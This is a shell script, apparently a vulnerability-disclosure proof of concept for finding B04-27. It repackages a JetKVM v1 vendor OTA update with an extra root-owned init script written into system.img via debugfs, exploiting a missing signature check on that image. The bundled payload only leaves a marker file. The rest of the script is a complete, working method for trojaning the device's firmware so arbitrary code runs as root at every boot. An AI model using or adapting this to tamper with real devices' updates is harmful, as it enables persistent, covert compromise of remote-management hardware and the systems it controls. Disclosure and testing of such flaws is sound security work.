#!/bin/sh
# Build a tampered OTA package for JetKVM v1 (B04-27) from the *original* vendor package.
#
# The only change is inside system.img: one extra init script /etc/init.d/S19poc (run as root by
# the vendor /etc/init.d/rcS at every boot). uboot.img and boot.img are copied unchanged, so the
# package is exactly what a "re-packed official release" looks like: no signature covers system.img
# anywhere in the chain (rk_ota, FIT hashes, U-Boot DTB), so nothing has to be re-signed.
#
# usage: build_poc_package.sh <original update_ota.tar> <output update_ota_poc.tar> [workdir]
set -eu
orig=$1
out=$2
work=${3:-$(mktemp -d)}
[ -f "$orig" ] || { echo "missing $orig" >&2; exit 2; }
mkdir -p "$work"
tar -xf "$orig" -C "$work" --no-same-owner uboot.img boot.img system.img

cat > "$work/S19poc" <<'EOF'
#!/bin/sh
# B04-27 PoC: marker left by the tampered system image (runs as root from /etc/init.d/rcS)
echo "[PoC-B04-27] injected /etc/init.d/S19poc executed as uid=$(id -u) on $(cat /etc/hostname)"
echo "poc-B04-27" > /tmp/poc_marker
EOF

# Inject the script into a *copy* of the ext4 system image (debugfs works unprivileged on a file).
debugfs -w -R "write $work/S19poc /etc/init.d/S19poc" "$work/system.img" > "$work/debugfs.log" 2>&1
debugfs -w -R "sif /etc/init.d/S19poc mode 0100755" "$work/system.img" >> "$work/debugfs.log" 2>&1
debugfs -w -R "sif /etc/init.d/S19poc uid 0" "$work/system.img" >> "$work/debugfs.log" 2>&1
debugfs -w -R "sif /etc/init.d/S19poc gid 0" "$work/system.img" >> "$work/debugfs.log" 2>&1

# Same member order as the vendor archive.
rm -f "$out"
tar -cf "$out" -C "$work" uboot.img boot.img system.img
echo "== tampered package: $out"
tar -tvf "$out"
echo "== injected inode"
debugfs -R "stat /etc/init.d/S19poc" "$work/system.img" 2>/dev/null | sed -n '1,8p'
echo "== sha256"
sha256sum "$out" "$work/uboot.img" "$work/boot.img" "$work/system.img"
